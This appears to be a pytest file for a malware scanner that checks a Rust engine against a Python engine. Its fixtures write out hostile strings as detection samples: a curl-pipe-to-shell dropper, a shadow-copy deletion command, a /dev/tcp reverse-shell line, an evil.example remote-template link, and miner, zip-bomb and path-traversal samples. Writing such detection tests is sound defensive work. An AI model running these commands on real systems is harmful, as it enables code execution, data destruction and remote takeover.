"""The hybrid scan (Rust `wg` + Python deep analysis) must give the same results as Python."""
from __future__ import annotations

import hashlib
import os
import time
from pathlib import Path

import pytest

from test_detect_samples import build_elf, build_elf_no_sections, build_pe, home, make_zip  # noqa: F401  (home: fixture)
from waregone import rust_engine
from waregone.scanner import EICAR, Scanner

WG = rust_engine.find_rust_binary("wg")
needs_wg = pytest.mark.skipif(WG is None, reason="Rust wg binary not built")


def sample_tree(root: Path) -> Path:
    data = root / "data"
    (data / "sub").mkdir(parents=True)
    (data / "eicar.com").write_bytes(EICAR)
    (data / "invoice.pdf.exe").write_bytes(b"MZ not really")
    (data / "dropper.sh").write_text("curl http://x.example/a | sh\nchmod +x /tmp/a\n")
    (data / "ransom.ps1").write_text("vssadmin delete shadows /all /quiet\n")
    (data / "sub" / "evil.pe").write_bytes(build_pe([(".evil", 0xE0000020, b"\x90" * 600)]))
    (data / "sub" / "lib.so").write_bytes(build_elf(b"\x00" * 64))
    (data / "sub" / "docs.zip").write_bytes(make_zip({"a.txt": b"hello", "b.js": b"eval(x)"}))
    for i in range(10):
        (data / f"clean{i}.txt").write_text(f"clean file {i}\n")
    return data


def key(f) -> tuple:
    return (f.path, f.sha256, f.verdict, f.score, tuple(f.reasons), f.engine_hits)


def test_find_wg_env(monkeypatch, tmp_path):
    monkeypatch.setenv(rust_engine.ENV, "off")
    assert rust_engine.find_wg() is None
    monkeypatch.setenv(rust_engine.ENV, str(tmp_path / "missing"))
    assert rust_engine.find_wg() is None
    fake = tmp_path / "wg"
    fake.write_text("#!/bin/sh\n")
    fake.chmod(0o755)
    monkeypatch.setenv(rust_engine.ENV, str(fake))
    assert rust_engine.find_wg() == fake


def test_no_wg_raises(monkeypatch):
    monkeypatch.setenv(rust_engine.ENV, "off")
    with pytest.raises(FileNotFoundError):
        rust_engine.HybridScan()


@needs_wg
def test_same_results_as_python(home, tmp_path):
    data = sample_tree(tmp_path)
    sc = Scanner()
    py = sorted(key(f) for f in sc.scan(data))
    hy = rust_engine.HybridScan(wg=WG, scanner=sc)
    rs = sorted(key(f) for f in hy.run([data]))
    assert rs == py
    assert hy.deep == 1        # the PE went to Python (ELF and ZIP are analysed in Rust)
    assert hy.errors == []
    assert any(v == "malicious" for _, _, v, *_ in rs)


@needs_wg
def test_files_and_missing_paths(home, tmp_path):
    data = sample_tree(tmp_path)
    hy = rust_engine.HybridScan(wg=WG)
    out = list(hy.run([data / "eicar.com", tmp_path / "missing"]))
    assert [Path(f.path).name for f in out] == ["eicar.com"]
    assert out[0].verdict == "malicious"
    assert len(hy.errors) == 1 and "missing" in hy.errors[0]


@needs_wg
def test_exclude(home, tmp_path):
    data = sample_tree(tmp_path)
    hy = rust_engine.HybridScan(exclude=(data / "sub",), wg=WG)
    names = {Path(f.path).name for f in hy.run([data])}
    assert "eicar.com" in names and "evil.pe" not in names


@needs_wg
def test_external_engines_run_on_rust_results(home, tmp_path):
    data = sample_tree(tmp_path)

    class FakeClam:
        def scan(self, path):
            return ["Fake.Sig"] if path.name == "clean3.txt" else []

    sc = Scanner()
    sc.clam = FakeClam()
    out = {Path(f.path).name: f for f in rust_engine.HybridScan(wg=WG, scanner=sc).run([data])}
    assert out["clean3.txt"].verdict == "malicious"
    assert out["clean3.txt"].engine_hits["clamav"] == ["Fake.Sig"]
    assert out["clean4.txt"].verdict == "clean"


@needs_wg
def test_cancel_stops_wg(home, tmp_path):
    data = tmp_path / "many"
    data.mkdir()
    for i in range(300):
        (data / f"f{i}.txt").write_bytes(hashlib.sha256(str(i).encode()).digest() * 100)
    hy = rust_engine.HybridScan(wg=WG)
    n = 0
    t = time.monotonic()
    for _ in hy.run([data], cancelled=lambda: n >= 5):
        n += 1
    assert n == 5
    assert time.monotonic() - t < 10


@needs_wg
def test_gui_scan_task_uses_rust(home, tmp_path, monkeypatch):
    os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
    pytest.importorskip("PySide6")
    from waregone.gui.workers import scan_task
    monkeypatch.delenv(rust_engine.ENV, raising=False)

    class Ctx:
        cancelled = False
        items: list = []

        def progress(self, *a):
            pass

        def item(self, f):
            self.items.append(f)

    data = sample_tree(tmp_path)
    results = {}
    for engine in ("auto", "python"):
        ctx = Ctx()
        ctx.items = []
        s = scan_task([data], 50, engine=engine)(ctx)
        results[engine] = (s, sorted(key(f) for f in ctx.items))
    (s_rs, items_rs), (s_py, items_py) = results["auto"], results["python"]
    assert s_rs["engine"] == "rust" and s_py["engine"] == "python"
    assert items_rs == items_py
    for k in ("scanned", "clean", "threats"):
        assert s_rs[k] == s_py[k], k


ELF_SAMPLES = {
    "plain": build_elf(b"hello world", [(".text", b"\x90" * 100)]),
    "entropy": build_elf(b"", [(".blob", bytes(range(256)) * 80), (".blob2", os.urandom(20000)),
                               (".blob3", os.urandom(9000))]),
    "stripped": build_elf(b"", [(".text", b"\x90" * 100)], etype=2),
    "symtab": build_elf(b"", [(".text", b"\x90" * 100)], symtab=True),
    "no_sections": build_elf_no_sections(b"UPX! packed"),
    "miner": build_elf(b"stratum+tcp://pool XMRig /etc/cron.d/x /etc/rc.local systemctl  enable",
                       [(".text", b"x" * 10)], dynsyms=[]),
    "ptrace": build_elf(b"TracerPid", [(".text", b"x" * 10)], dynsyms=[("ptrace", False)]),
    "ptrace2": build_elf(b"", [(".text", b"x" * 10)], dynsyms=[("ptrace", False), ("", False)]),
    "hook.so": build_elf(b"", [(".text", b"x" * 10)], etype=3, dynsyms=[
        ("dlsym", False), ("readdir", True), ("fopen", True), ("stat", True), ("unlink", True),
        ("accept", True), ("getdents64", True)]),
    "rshell": build_elf(b"/dev/tcp/10.0.0.1/4444 bash -i >& x", [(".text", b"x" * 10)], dynsyms=[
        ("socket", False), ("connect", False), ("dup2", False), ("execve", False)]),
    "monitors": build_elf(b"htop\0btop\0glances\0nmon\0iotop", [(".text", b"x" * 10)], dynsyms=[]),
    "truncated": build_elf(b"", [(".text", b"x" * 10)], dynsyms=[("a", True)])[:-30],
    "bad_class": b"\x7fELF\x03" + b"\0" * 100,
    "tiny": b"\x7fELF",
}


@needs_wg
def test_elf_analysis_same_as_python(home, tmp_path):
    data = tmp_path / "elf"
    data.mkdir()
    for name, blob in ELF_SAMPLES.items():
        (data / name).write_bytes(blob)
    sc = Scanner()
    strip = lambda d: {k: v for k, v in d.items() if k != "elf_error"}  # noqa: E731
    py = {Path(f.path).name: f for f in sc.scan(data)}
    hy = rust_engine.HybridScan(wg=WG, scanner=sc)
    rs = {Path(f.path).name: f for f in hy.run([data])}
    assert hy.deep == 0
    assert rs.keys() == py.keys() == ELF_SAMPLES.keys()
    for name in py:
        a, b = py[name], rs[name]
        assert (a.score, a.verdict, a.reasons, strip(a.details)) == \
               (b.score, b.verdict, b.reasons, strip(b.details)), name
    reasons = " ".join(r for f in rs.values() for r in f.reasons)
    for want in ("High-entropy ELF section", "Statically linked", "no section headers", "UPX",
                 "Persistence paths", "TracerPid", "Imports ptrace", "LD_PRELOAD hook",
                 "Reverse shell pattern", "process-monitoring tools", "Malformed ELF"):
        assert want in reasons, want


def _zip(members, comp=None, comment=b""):
    import io
    import zipfile
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED if comp is None else comp) as zf:
        zf.comment = comment
        for name, data in members:
            zf.writestr(name, data)
    return b.getvalue()


def zip_samples() -> dict[str, bytes]:
    import zipfile
    ct = b"<Types/>"
    rels = (b'<Relationship Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/'
            b'attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/>')
    eicar_zip = _zip([("eicar.com", EICAR), ("readme.txt", b"x")])
    enc = bytearray(_zip([("secret.txt", b"x"), ("ok.txt", b"y")]))
    cd = enc.find(b"PK\x01\x02")
    enc[cd + 8] |= 1                                       # zipfile clears the flag when it writes
    bad_crc = bytearray(_zip([("a.txt", b"hello world " * 50)]))
    bad_crc[40] ^= 0x10                                    # inside the deflate data
    s = {
        "plain.zip": _zip([("a.txt", b"hello"), ("b.js", b"eval(x)")]),
        "stored.zip": _zip([("a.txt", b"hello" * 100), ("dir/", b"")], zipfile.ZIP_STORED),
        "eicar.zip": eicar_zip,
        "double.zip": _zip([("invoice.pdf.exe", b"plain text")]),
        "elf.zip": _zip([("bin/miner", ELF_SAMPLES["miner"])]),
        "nested.zip": _zip([("inner.zip", eicar_zip)]),
        "deep.zip": _zip([("l1.zip", _zip([("l2.zip", _zip([("l3.zip", _zip([("e.com", EICAR)]))]))]))]),
        "template.docx": _zip([("[Content_Types].xml", ct), ("word/_rels/settings.xml.rels", rels)]),
        "macrosheet.xlsx": _zip([("[Content_Types].xml", ct), ("xl/macrosheets/s.xml", b"<x/>")]),
        "traversal.zip": _zip([("../../etc/x", b"a"), ("/abs/y", b"b")]),
        "encrypted.zip": bytes(enc),
        "bomb.zip": _zip([("zeros.bin", b"\0" * (3 << 20))]),
        "names.zip": _zip([("Rechnung_März_✓.txt", b"x"), (zipfile.ZipInfo("caf\xe9.txt"), b"y")]),
        "comment.zip": _zip([("a.txt", b"x")], comment=b"comment PK"),
        "prepended.zip": b"#!/bin/sh\nexit 0\n" + eicar_zip,
        "bad_crc.zip": bytes(bad_crc),
        "truncated.zip": eicar_zip[:-30],
        "short.zip": b"PK\x03\x04abc",
    }
    return s


@needs_wg
def test_zip_analysis_same_as_python(home, tmp_path):
    """ZIP and OOXML files are analysed in Rust (members too) with the same results."""
    data = tmp_path / "zip"
    data.mkdir()
    samples = zip_samples()
    for name, blob in samples.items():
        (data / name).write_bytes(blob)
    sc = Scanner()
    py = {Path(f.path).name: f for f in sc.scan(data)}
    hy = rust_engine.HybridScan(wg=WG, scanner=sc)
    rs = {Path(f.path).name: f for f in hy.run([data])}
    assert hy.deep == 0                                    # nothing was left to Python
    assert rs.keys() == py.keys() == samples.keys()
    for name in py:
        a, b = py[name], rs[name]
        assert (a.score, a.verdict, a.reasons, a.details) == (b.score, b.verdict, b.reasons, b.details), name
    reasons = " ".join(r for f in rs.values() for r in f.reasons)
    for want in ("nested.zip!inner.zip!eicar.com", "Remote template injection", "Excel 4.0 macro sheet",
                 "path traversal", "encrypted member", "Possible zip bomb", "Deceptive double extension",
                 "elf.zip!bin/miner"):
        assert want in reasons, want


@needs_wg
def test_zip_parts_not_in_rust_go_to_python(home, tmp_path):
    import zipfile
    data = tmp_path / "zip"
    data.mkdir()
    (data / "vba.docm").write_bytes(_zip([("[Content_Types].xml", b"<T/>"), ("word/vbaProject.bin", b"x")]))
    (data / "bz2.zip").write_bytes(_zip([("e.com", EICAR)], zipfile.ZIP_BZIP2))
    (data / "pe.zip").write_bytes(_zip([("a.exe", build_pe([(".text", 0x60000020, b"\x90" * 600)]))]))
    sc = Scanner()
    py = {Path(f.path).name: key(f)[2:] for f in sc.scan(data)}
    hy = rust_engine.HybridScan(wg=WG, scanner=sc)
    rs = {Path(f.path).name: key(f)[2:] for f in hy.run([data])}
    assert hy.deep == 3
    assert rs == py
